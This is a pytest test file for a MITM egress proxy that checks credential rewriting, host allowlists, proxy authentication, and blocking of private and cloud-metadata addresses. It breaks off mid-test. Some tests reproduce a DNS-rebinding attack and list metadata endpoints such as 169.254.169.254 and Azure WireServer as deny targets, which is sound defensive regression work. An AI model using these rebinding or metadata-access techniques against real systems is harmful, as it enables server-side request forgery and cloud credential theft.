"""Tests for omnigent.inner.egress.proxy — MITM proxy with rule enforcement."""

from __future__ import annotations

import asyncio
import base64
import contextlib
import socket
import ssl
import subprocess
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from functools import partial
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock, Mock

import h2.config
import h2.connection
import h2.events
import pytest

from omnigent.inner.claude_gateway_shim import gateway_body_transform
from omnigent.inner.claude_model_access import ClaudeModelAccess
from omnigent.inner.credential_proxy import (
    CODEX_GATEWAY_TOKEN_ENV,
    SYNTHETIC_CREDENTIAL_PREFIX,
    CredentialRewriteRule,
    RefreshingSecretProvider,
    prepare_credential_proxy_runtime,
)
from omnigent.inner.datamodel import (
    CredentialProxyEntry,
    CredentialProxySpec,
    CredentialSourceSpec,
)
from omnigent.inner.egress import controller
from omnigent.inner.egress import http2 as http2_module
from omnigent.inner.egress import proxy as proxy_module
from omnigent.inner.egress.ca import ensure_ca, ensure_ca_bundle
from omnigent.inner.egress.certs import HostCertCache
from omnigent.inner.egress.proxy import EgressProxy, RequestBodyTransform
from omnigent.inner.egress.rules import parse_rules
from omnigent.inner.sandbox import SandboxPolicy
from omnigent.spec.parser import _parse_credential_proxy
from tests._helpers.egress_h2 import h2_client_exchange as _h2_client_exchange
from tests._helpers.egress_h2 import (
    h2_client_multi_stream_exchange,
    https_connect_request,
    plain_http_proxy_request,
    resolve_to_ips,
)


@pytest.fixture()
def ca_paths(tmp_path: Path) -> tuple[Path, Path, Path]:
    """Generate CA cert, key, and bundle for testing."""
    cert_path, key_path = ensure_ca(cache_dir=tmp_path)
    bundle_path = ensure_ca_bundle(cert_path, cache_dir=tmp_path)
    return cert_path, key_path, bundle_path


@pytest.mark.parametrize("missing_h2", [False, True])
def test_terminal_and_egress_import_without_loading_h2(missing_h2: bool) -> None:
    script = """
import sys
if sys.argv[1] == "True":
    sys.modules["h2"] = None
import omnigent.inner.terminal
import omnigent.inner.egress
if sys.argv[1] == "True":
    del sys.modules["h2"]
assert not any(name == "h2" or name.startswith("h2.") for name in sys.modules)
"""
    result = subprocess.run(
        [sys.executable, "-c", script, str(missing_h2)],
        capture_output=True,
        text=True,
        timeout=30,
    )
    assert result.returncode == 0, result.stderr


@pytest.mark.asyncio
@pytest.mark.parametrize("fail", [False, True])
async def test_concurrent_credentials_share_resolution_without_exhausting_executor(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    fail: bool,
) -> None:
    started = threading.Event()
    released = threading.Event()

    class Provider:
        calls = 0

        def resolve(self) -> str:
            self.calls += 1
            started.set()
            if not released.wait(10):
                raise TimeoutError("test broker was not released")
            if fail:
                raise RuntimeError("sensitive broker error")
            return "replacement"

    provider = Provider()
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        [],
        cert_path,
        key_path,
        credential_rewrites=[
            CredentialRewriteRule(
                host="github.com",
                scheme="basic",
                username="x-access-token",
                secret_provider=provider.resolve,
            ),
            CredentialRewriteRule(
                host="api.github.com", scheme="token", secret_provider=provider.resolve
            ),
        ],
    )
    loop = asyncio.get_running_loop()
    tasks = []
    with ThreadPoolExecutor(max_workers=2) as executor:
        monkeypatch.setattr(loop, "_default_executor", executor)
        try:
            tasks = [
                asyncio.create_task(
                    proxy._rewrite_authorization_async(
                        method="GET",
                        host="github.com" if index % 2 else "api.github.com",
                        headers_raw=b"Host: github.com\r\n\r\n",
                    )
                )
                for index in range(64)
            ]
            async with asyncio.timeout(3):
                while not started.is_set():
                    await asyncio.sleep(0.01)
            tasks[0].cancel()
            with pytest.raises(asyncio.CancelledError):
                await tasks[0]
            assert await asyncio.wait_for(asyncio.to_thread(lambda: "available"), 3) == "available"
            assert provider.calls == 1
            assert all(not task.done() for task in tasks[1:])
            released.set()
            results = await asyncio.wait_for(asyncio.gather(*tasks[1:]), 3)
            assert provider.calls == 1
            if fail:
                assert all(result.status_code == 502 for result in results)
                assert all(result.error == "Credential source unavailable" for result in results)
                assert all(result.headers == b"" for result in results)
            else:
                expected_basic = base64.b64encode(b"x-access-token:replacement")
                assert all(result.error is None for result in results)
                assert all(
                    b"token replacement" in result.headers or expected_basic in result.headers
                    for result in results
                )
            assert not proxy._credential_resolutions
            if fail:
                fail = False
                recovered = await proxy._rewrite_authorization_async(
                    method="GET",
                    host="api.github.com",
                    headers_raw=b"Host: api.github.com\r\n\r\n",
                )
                assert recovered.error is None
                assert b"token replacement" in recovered.headers
                assert provider.calls == 2
        finally:
            released.set()
            for task in tasks:
                task.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "method,host,auth,error",
    [
        ("TRACE", "github.com", "", None),
        ("GET", "github.com", "Authorization: token foreign\r\n", None),
        ("GET", "example.com", "", None),
        ("GET", "example.com", "Authorization: token oa_cred_test\r\n", "not allowed"),
        (
            "GET",
            "github.com",
            "Authorization: token oa_cred_test\r\nAuthorization: token oa_cred_wrong\r\n",
            "not allowed",
        ),
    ],
)
async def test_async_rewrite_does_not_resolve_unneeded_or_rejected_credentials(
    ca_paths: tuple[Path, Path, Path],
    method: str,
    host: str,
    auth: str,
    error: str | None,
) -> None:
    resolver = Mock(side_effect=AssertionError("credential should not be resolved"))
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        [],
        cert_path,
        key_path,
        credential_rewrites=[
            CredentialRewriteRule(
                host="github.com",
                scheme="token",
                synthetic="oa_cred_test",
                secret_provider=resolver,
            ),
        ],
    )
    headers = f"Host: {host}\r\n{auth}\r\n".encode()
    result = await proxy._rewrite_authorization_async(
        method=method, host=host, headers_raw=headers
    )
    if error is None:
        assert result.error is None
        assert result.headers == headers
    else:
        assert result.error is not None and error in result.error
    resolver.assert_not_called()


@pytest.mark.asyncio
async def test_proxy_start_stop_tcp(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """Proxy can start on TCP, get a port, and stop cleanly."""
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["GET example.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)

    port = await proxy.start_tcp()
    # Port is a valid non-zero number
    assert port > 0
    assert proxy.port == port

    await proxy.stop()
    # After stop, port raises
    with pytest.raises(RuntimeError):
        _ = proxy.port


@pytest.mark.asyncio
async def test_proxy_start_unix(ca_paths: tuple[Path, Path, Path], short_tmp_parent: Path) -> None:
    """Proxy can listen on a Unix socket."""
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["GET example.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)

    # short_tmp_parent (not tmp_path): the AF_UNIX path cap overflows on macOS.
    sock_path = short_tmp_parent / "test.sock"
    await proxy.start_unix(sock_path)

    # Socket file is created
    assert sock_path.exists()
    await proxy.stop()


def test_controller_rejects_unauthenticated_credential_rewrites_before_setup(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    resolve_secret = Mock(side_effect=AssertionError("credential must not be resolved"))
    setup = Mock(side_effect=AssertionError("proxy setup must not start"))
    monkeypatch.setattr(controller, "IS_WINDOWS", False)
    monkeypatch.setattr(controller, "ensure_ca", setup)
    monkeypatch.setattr(controller, "EgressProxy", setup)
    monkeypatch.setattr(ClaudeModelAccess, "create_proxy", setup)

    with pytest.raises(ValueError, match="credential rewrites require proxy authentication"):
        controller.start_egress_proxy(
            rules=[],
            tmpdir=tmp_path,
            allow_private_destinations=False,
            require_auth=False,
            credential_rewrites=[
                CredentialRewriteRule(
                    host="api.example.test", scheme="bearer", secret_provider=resolve_secret
                )
            ],
        )

    setup.assert_not_called()
    resolve_secret.assert_not_called()
    assert not list(tmp_path.iterdir())


@pytest.mark.parametrize(
    "failure",
    [
        "listener-error",
        "readiness-timeout",
        "startup-completes-at-deadline",
        "listener-fails-at-deadline",
        "cleanup-overlaps-timeout",
    ],
)
def test_controller_startup_failure_reaches_caller_and_releases_resources(
    ca_paths: tuple[Path, Path, Path],
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    failure: str,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    scratch = tmp_path / "proxy"
    scratch.mkdir()
    proxy = EgressProxy([], cert_path, key_path)
    listener = Mock(close=Mock(), wait_closed=AsyncMock())
    entered_start = threading.Event()
    ready = threading.Event()
    startup_tasks: list[asyncio.Task[None]] = []
    worker_threads: list[threading.Thread] = []
    loops: list[asyncio.AbstractEventLoop] = []
    listener_error = OSError("listener unavailable")
    cleanup_entered = threading.Event()
    cleanup_release = asyncio.Event()
    original_stop = proxy.stop
    startup_pending_future: asyncio.Future[None] | None = None

    async def stop_proxy() -> None:
        if failure == "cleanup-overlaps-timeout":
            cleanup_entered.set()
            await cleanup_release.wait()
        await original_stop()

    async def start_listener(_path: str) -> None:
        nonlocal startup_pending_future
        loop = asyncio.get_running_loop()
        loops.append(loop)
        worker_threads.append(threading.current_thread())
        task = asyncio.current_task()
        assert task is not None
        startup_tasks.append(task)
        # A partially started listener must also be closed on startup failure.
        proxy._servers.append(listener)
        if failure in ("listener-error", "listener-fails-at-deadline", "cleanup-overlaps-timeout"):
            entered_start.set()
            raise listener_error
        startup_pending = loop.create_future()
        if failure == "startup-completes-at-deadline":
            startup_pending_future = startup_pending
        entered_start.set()
        await startup_pending

    def readiness_wait(timeout: float) -> bool:
        if failure == "listener-error":
            return ready.wait(timeout)
        assert entered_start.wait(1), "proxy thread did not enter listener startup"
        if failure == "startup-completes-at-deadline":
            assert startup_pending_future is not None
            loops[0].call_soon_threadsafe(startup_pending_future.set_result, None)
            assert ready.wait(1)
        if failure == "listener-fails-at-deadline":
            worker_threads[0].join(timeout=1)
            assert loops[0].is_closed()
        if failure == "cleanup-overlaps-timeout":
            assert cleanup_entered.wait(1)
            loop = loops[0]
            call_soon_threadsafe = loop.call_soon_threadsafe

            def release_after_timeout(callback, *args) -> None:
                call_soon_threadsafe(callback, *args)
                call_soon_threadsafe(cleanup_release.set)

            monkeypatch.setattr(loop, "call_soon_threadsafe", release_after_timeout)
        return False

    # The listener is stubbed, so exercise the lifecycle on every host.
    monkeypatch.setattr(controller, "IS_WINDOWS", False)
    monkeypatch.setattr(controller, "ensure_ca", lambda: (cert_path, key_path))
    monkeypatch.setattr(controller, "ensure_ca_bundle", lambda _cert: bundle_path)
    monkeypatch.setattr(controller, "EgressProxy", Mock(return_value=proxy))
    monkeypatch.setattr(proxy, "start_unix", start_listener)
    monkeypatch.setattr(proxy, "stop", stop_proxy)
    # Keep Thread's own bootstrap event real; only the controller's wait expires.
    monkeypatch.setattr(
        controller,
        "threading",
        SimpleNamespace(
            Thread=threading.Thread,
            Event=Mock(
                side_effect=[
                    SimpleNamespace(set=ready.set, wait=readiness_wait),
                    threading.Event(),
                    threading.Event(),
                ]
            ),
        ),
    )

    error_type = OSError if failure == "listener-error" else TimeoutError
    message = "could not start" if failure == "listener-error" else "did not become ready"
    try:
        with pytest.raises(error_type, match=message) as raised:
            controller.start_egress_proxy(
                rules=[],
                tmpdir=scratch,
                allow_private_destinations=False,
                require_auth=True,
            )

        if failure == "listener-error":
            assert raised.value.__cause__ is listener_error
        assert len(worker_threads) == 1
        assert not worker_threads[0].is_alive()
        assert loops[0].is_closed()
        listener.close.assert_called_once_with()
        listener.wait_closed.assert_awaited_once_with()
        assert proxy._servers == []
        assert all(task.done() for task in startup_tasks)
        if failure == "readiness-timeout":
            assert startup_tasks[0].cancelled()
        elif failure == "startup-completes-at-deadline":
            assert startup_tasks[0].result() is None
    finally:
        for loop, worker in zip(loops, worker_threads, strict=True):
            if worker.is_alive():
                loop.call_soon_threadsafe(asyncio.BaseEventLoop.stop, loop)
                worker.join(timeout=1)


@pytest.mark.asyncio
async def test_proxy_blocks_disallowed_http_request(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """Plain HTTP requests to disallowed hosts get 403."""
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["GET allowed.example.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)
    port = await proxy.start_tcp()

    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        # Send a plain HTTP proxy request to a blocked host
        request = (
            b"GET http://blocked.example.com/secret HTTP/1.1\r\nHost: blocked.example.com\r\n\r\n"
        )
        writer.write(request)
        await writer.drain()

        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()

        # Should be a 403 Forbidden response
        assert b"403 Forbidden" in response
        assert b"denied by policy" in response
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_proxy_blocks_disallowed_connect(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """CONNECT to a disallowed host is rejected before TLS handshake."""
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["GET allowed.example.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)
    port = await proxy.start_tcp()

    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        # Send CONNECT to blocked host
        request = b"CONNECT evil.com:443 HTTP/1.1\r\nHost: evil.com\r\n\r\n"
        writer.write(request)
        await writer.drain()

        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()

        # Should reject with 403 (host not in any rule)
        assert b"403 Forbidden" in response
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_proxy_allows_connect_to_permitted_host(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """CONNECT to a permitted host returns 200 Connection Established."""
    cert_path, key_path, _ = ca_paths
    rules = parse_rules(["GET allowed.example.com/**"])
    proxy = EgressProxy(rules, cert_path, key_path)
    port = await proxy.start_tcp()

    # Resolve the allowed upstream to a global IP so the (now
    # fail-closed) destination check passes and the CONNECT reaches
    # the 200 stage. 127.0.0.1 stays mapped to itself for the test
    # client's own connection to the proxy.
    loop = asyncio.get_event_loop()
    monkeypatch.setattr(
        loop,
        "getaddrinfo",
        _stub_getaddrinfo_resolving(
            {"allowed.example.com": "93.184.216.34", "127.0.0.1": "127.0.0.1"}
        ),
    )

    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        # CONNECT to allowed host — the host check passes
        request = b"CONNECT allowed.example.com:443 HTTP/1.1\r\nHost: allowed.example.com\r\n\r\n"
        writer.write(request)
        await writer.drain()

        # Read the 200 Connection Established response
        response = await asyncio.wait_for(reader.readline(), timeout=5)
        # Consume remaining header
        while True:
            line = await asyncio.wait_for(reader.readline(), timeout=2)
            if line == b"\r\n" or line == b"\n" or not line:
                break

        writer.close()

        # Host is allowed, so we get a 200 (even though TLS will fail
        # since there's no real server — we just verify the CONNECT
        # was accepted)
        assert b"200" in response
    finally:
        await proxy.stop()


# ---------------------------------------------------------------------------
# S2 — destination-IP block (``_assert_destination_allowed``)
# ---------------------------------------------------------------------------


def _stub_getaddrinfo_to(ip: str) -> callable:
    """Return a ``loop.getaddrinfo`` replacement that resolves any host
    to a single ``(AF_INET / AF_INET6, SOCK_STREAM, ...)`` record for
    *ip* — lets us unit-test the destination check without DNS or
    network reachability.
    """
    import ipaddress as _ip

    family = socket.AF_INET6 if _ip.ip_address(ip).version == 6 else socket.AF_INET

    async def _fake(host: str, port: int, *, type: int = 0) -> list:
        if family == socket.AF_INET:
            sockaddr = (ip, port)
        else:
            sockaddr = (ip, port, 0, 0)
        return [(family, socket.SOCK_STREAM, 0, "", sockaddr)]

    return _fake


def _stub_getaddrinfo_resolving(host_to_ip: dict[str, str]) -> callable:
    """Return a ``loop.getaddrinfo`` replacement that resolves the
    hosts in *host_to_ip* to a single global ``AF_INET`` record and
    raises ``socket.gaierror`` for any other host.

    Used by CONNECT / HTTP forwarding tests that need a specific
    upstream hostname to pass ``_assert_destination_allowed`` (which
    now fails closed on DNS errors) so the test can reach the TLS /
    relay stage it actually exercises. Unlisted hosts fail loudly
    rather than silently resolving somewhere unexpected.
    """

    async def _fake(host: str, port: int, *, type: int = 0) -> list:
        ip = host_to_ip.get(host)
        if ip is None:
            raise socket.gaierror(socket.EAI_NONAME, f"unstubbed host {host!r}")
        return [(socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", (ip, port))]

    return _fake


@pytest.mark.asyncio
async def test_s2_assert_destination_blocks_loopback_by_default(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """``127.0.0.1`` is rejected (``not is_global``) under the default
    ``block_private_destinations=True``.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.example.com/**"]), cert_path, key_path)

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to("127.0.0.1"))

    with pytest.raises(PermissionError, match=r"127\.0\.0\.1"):
        await proxy._assert_destination_allowed("trap.example.com", 443)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "ip",
    [
        "10.0.0.5",
        "172.16.0.5",
        "192.168.1.10",
        "169.254.169.254",
        "::1",
        "fd00::1",
    ],
)
async def test_s2_assert_destination_blocks_private_and_link_local_ranges(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    ip: str,
) -> None:
    """Private, loopback, link-local, and ULA destinations remain
    blocked by default even when the hostname matches an egress rule.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.example.com/**"]), cert_path, key_path)

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to(ip))

    with pytest.raises(PermissionError, match=ip.replace(".", r"\.")):
        await proxy._assert_destination_allowed("trap.example.com", 443)


@pytest.mark.asyncio
async def test_s2_assert_destination_blocks_cgnat_alibaba_imds(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Alibaba Cloud IMDS at ``100.100.100.200`` sits in RFC 6598
    CGNAT — ``is_private`` is False but ``is_global`` is False. This
    test locks in the ``not is_global`` check; regressing to the old
    ``is_private`` check would let Alibaba metadata leak through.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.example.com/**"]), cert_path, key_path)

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to("100.100.100.200"))

    with pytest.raises(PermissionError, match=r"100\.100\.100\.200"):
        await proxy._assert_destination_allowed("alibaba.example.com", 80)


@pytest.mark.asyncio
async def test_s2_assert_destination_blocks_azure_wireserver(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Azure WireServer at ``168.63.129.16`` is a publicly-routable
    IP (``is_global=True``, ``is_private=False``) but is routed only
    inside the Azure tenant — it leaks instance metadata and serves
    as the guest-agent / boot DNS anchor. The proxy MUST refuse it
    by default via the ``_CLOUD_TRAP_NETWORKS`` denylist; otherwise
    a wildcard rule with a DNS-rebound subdomain would let an agent
    exfiltrate the Azure host's credentials. Regression guard for
    "the hardcoded CSP trap list got deleted".
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.example.com/**"]), cert_path, key_path)

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to("168.63.129.16"))

    with pytest.raises(PermissionError, match=r"168\.63\.129\.16"):
        await proxy._assert_destination_allowed("wire.example.com", 80)


@pytest.mark.asyncio
async def test_s2_assert_destination_allows_global_address(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A normal globally-routable IP (``93.184.216.34`` = example.com)
    must pass — proves the check isn't accidentally deny-all.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.example.com/**"]), cert_path, key_path)

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to("93.184.216.34"))

    await proxy._assert_destination_allowed("example.com", 443)


@pytest.mark.asyncio
async def test_s2_assert_destination_skips_check_when_opt_in(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """With ``block_private_destinations=False`` (the auditable opt-
    in for intranet workloads), even the hardcoded cloud-trap list
    is bypassed. The opt-in is global by design — see the
    ``egress_allow_private_destinations`` docstring in
    ``OSEnvSandboxSpec``.

    Returns ``None`` (no pinned IP) so the caller falls back to
    connecting by hostname.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        parse_rules(["GET *.example.com/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
    )

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to("168.63.129.16"))

    pinned = await proxy._assert_destination_allowed("wire.example.com", 80)
    # None signals "blocking disabled" so the connect path uses the
    # hostname. A non-None return here would mean the opt-in stopped
    # short-circuiting and started resolving/pinning anyway.
    assert pinned is None


@pytest.mark.asyncio
async def test_s2_assert_destination_returns_pinned_ip_for_global(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A globally-routable host must return the exact validated IP so
    the caller connects to that pinned address instead of re-resolving
    the hostname (the DNS-rebinding window this method closes).

    Regression guard: the pre-fix method returned ``None``, so the
    connect path performed a second, independent ``getaddrinfo`` —
    asserting the concrete IP comes back here proves the pin contract.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.example.com/**"]), cert_path, key_path)

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo_to("93.184.216.34"))

    pinned = await proxy._assert_destination_allowed("example.com", 443)
    # The returned IP must be the validated address, byte-for-byte —
    # this is what the caller pins the TCP connection to. A None or a
    # different value would mean the connect path re-resolves and the
    # rebinding defense is defeated.
    assert pinned == "93.184.216.34"


@pytest.mark.asyncio
async def test_s2_assert_destination_fails_closed_on_dns_error(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A DNS resolution failure (``socket.gaierror``) MUST raise
    :exc:`PermissionError` (fail closed), not return silently.

    This is the core DNS-rebinding fix: the pre-fix code caught
    ``gaierror`` and returned (fail open), after which the connect
    path re-resolved the hostname — letting an attacker who fails the
    first lookup return a private IP on the second. Failing closed
    here removes that bypass. If this test passes against code that
    ``return``s on ``gaierror``, the fix has regressed.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.rebind.test/**"]), cert_path, key_path)

    async def _raise_gaierror(host: str, port: int, **kwargs: object) -> list:
        raise socket.gaierror(socket.EAI_NONAME, "Name or service not known")

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _raise_gaierror)

    with pytest.raises(PermissionError, match=r"DNS resolution failed"):
        await proxy._assert_destination_allowed("attacker.rebind.test", 443)


@pytest.mark.asyncio
async def test_s2_dns_rebinding_fail_then_loopback_is_blocked_e2e(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """End-to-end DNS-rebinding regression through the public proxy.

    Reproduces the attack PoC: the attacker-controlled host fails
    the first DNS lookup and resolves to ``127.0.0.1`` on the next.
    A real loopback HTTP server returns a marker body; the test
    asserts the proxy returns ``403`` and the marker is NEVER seen,
    and that the host was resolved exactly once (the connect path
    did not re-resolve).

    On the pre-fix (fail-open + re-resolve) code, the first lookup's
    ``gaierror`` would be swallowed, the connect path would re-resolve
    to ``127.0.0.1``, reach the loopback server, and the response would
    carry the marker with a ``200`` status (and the lookup count would
    be 2). This test fails loudly in that case.
    """
    marker = b"PRIVATE-DESTINATION-REACHED"

    async def _serve_marker(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        """Minimal loopback HTTP origin that always answers with the
        marker body, standing in for a private/internal service the
        egress policy is meant to block.
        """
        await asyncio.wait_for(reader.readline(), timeout=5)
        while True:
            line = await asyncio.wait_for(reader.readline(), timeout=5)
            if line in (b"\r\n", b"\n", b""):
                break
        writer.write(
            b"HTTP/1.1 200 OK\r\nContent-Length: "
            + str(len(marker)).encode()
            + b"\r\nConnection: close\r\n\r\n"
            + marker
        )
        await writer.drain()
        writer.close()

    marker_server = await asyncio.start_server(_serve_marker, "127.0.0.1", 0)
    marker_port = marker_server.sockets[0].getsockname()[1]

    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(parse_rules(["GET *.rebind.test/**"]), cert_path, key_path)
    proxy_port = await proxy.start_tcp()

    loop = asyncio.get_event_loop()
    real_getaddrinfo = loop.getaddrinfo
    lookup_count = 0

    async def _rebinding_getaddrinfo(host: str, port: int, **kwargs: object) -> list:
        """Resolve the attacker host with a fail-then-loopback rebind;
        defer every other host (e.g. the test client's own
        ``127.0.0.1``) to the real resolver.
        """
        nonlocal lookup_count
        if host == "attacker.rebind.test":
            lookup_count += 1
            if lookup_count == 1:
                raise socket.gaierror(socket.EAI_NONAME, "Name or service not known")
            return [
                (socket.AF_INET, socket.SOCK_STREAM, socket.IPPROTO_TCP, "", ("127.0.0.1", port))
            ]
        return await real_getaddrinfo(host, port, **kwargs)

    monkeypatch.setattr(loop, "getaddrinfo", _rebinding_getaddrinfo)

    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
        request = (
            f"GET http://attacker.rebind.test:{marker_port}/x HTTP/1.1\r\n"
            f"Host: attacker.rebind.test:{marker_port}\r\n\r\n"
        ).encode()
        writer.write(request)
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()
    finally:
        await proxy.stop()
        marker_server.close()
        await marker_server.wait_closed()

    # Blocked: the first lookup's gaierror fails closed, so the proxy
    # never opens the upstream connection. A 200 here would mean the
    # fail-open path resurfaced.
    assert b"403 Forbidden" in response, (
        f"Expected 403 (fail-closed on DNS error). Got: {response[:200]!r}. "
        "A non-403 means _assert_destination_allowed no longer fails closed."
    )
    # The loopback origin must never be reached. The marker appearing
    # is the literal DNS-rebinding exploit succeeding.
    assert marker not in response, (
        "Private loopback destination was reached despite the block — "
        "DNS-rebinding bypass has regressed."
    )
    # Exactly one resolution: the connect path did not perform a second,
    # independent lookup. 2 would mean the host was re-resolved after the
    # check (the TOCTOU window the pinning fix removes).
    assert lookup_count == 1, (
        f"Expected exactly 1 DNS resolution (fail-closed, no re-resolve), "
        f"got {lookup_count}. 2 means the connect path re-resolved the "
        f"hostname after the guard — the rebinding bypass is back."
    )


# ---------------------------------------------------------------------------
# S4 — per-helper Proxy-Authorization (cross-helper isolation)
# ---------------------------------------------------------------------------


def _basic_auth_header_bytes(token: str) -> bytes:
    """Construct the header bytes a well-behaved HTTP client emits
    when the proxy URL is ``http://omnigent:<token>@host:port``.
    """
    import base64

    return b"Basic " + base64.b64encode(f"omnigent:{token}".encode())


@pytest.mark.asyncio
async def test_s4_proxy_returns_407_without_proxy_authorization(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """An ``EgressProxy`` constructed with ``auth_token=...`` MUST
    reject every inbound connection that doesn't carry the matching
    ``Proxy-Authorization`` header. The check fires BEFORE rule
    enforcement so a same-UID prober can't distinguish "wrong token"
    from "rule mismatch" from "would-have-been-allowed" — they all
    look like 407.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        parse_rules(["GET allowed.example.com/**"]),
        cert_path,
        key_path,
        auth_token="correct-horse-battery-staple",
    )
    port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            b"GET http://allowed.example.com/x HTTP/1.1\r\nHost: allowed.example.com\r\n\r\n"
        )
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()

        assert b"407 Proxy Authentication Required" in response, (
            f"Expected 407 from auth-protected proxy on un-authed "
            f"request. Got: {response[:200]!r}. Regression: a "
            f"same-UID attacker can now use the proxy."
        )
        assert b'Proxy-Authenticate: Basic realm="omnigent"' in response
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_s4_proxy_returns_407_for_wrong_token(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A client that sends the WRONG token gets the same 407 as one
    that sent no token at all. Crucial that the responses are
    indistinguishable so the attacker can't binary-search the token
    by observing differential timing or response bodies.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        parse_rules(["GET allowed.example.com/**"]),
        cert_path,
        key_path,
        auth_token="the-real-token",
    )
    port = await proxy.start_tcp()
    try:
        wrong = _basic_auth_header_bytes("totally-wrong-token")
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            b"GET http://allowed.example.com/x HTTP/1.1\r\n"
            b"Host: allowed.example.com\r\n"
            b"Proxy-Authorization: " + wrong + b"\r\n"
            b"\r\n"
        )
        await writer.drain()
        response = await asyncio.wait_for(reader.read(4096), timeout=5)
        writer.close()
        assert b"407 Proxy Authentication Required" in response
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_s4_proxy_accepts_correct_token_then_enforces_rules(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """With the correct token, the request proceeds to rule
    enforcement. We send a CONNECT to a host NOT in the allowlist
    and expect a 403 (rule mismatch), proving the auth check
    passed AND that rule checks still fire after auth succeeds.
    """
    cert_path, key_path, _ = ca_paths
    proxy = EgressProxy(
        parse_rules(["GET allowed.example.com/**"]),
        cert_path,
        key_path,
        auth_token="the-real-token",
    )
    port = await proxy.start_tcp()
    try:
        correct = _basic_auth_header_bytes("the-real-token")
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(
            b"CONNECT blocked.example.com:443 HTTP/1.1\r\n"
            b"Host: blocked.example.com\r\n"
            b"Proxy-Authorization: " + correct + b"\r\n"
            b"\r\n"
        )
        await writer.drain()
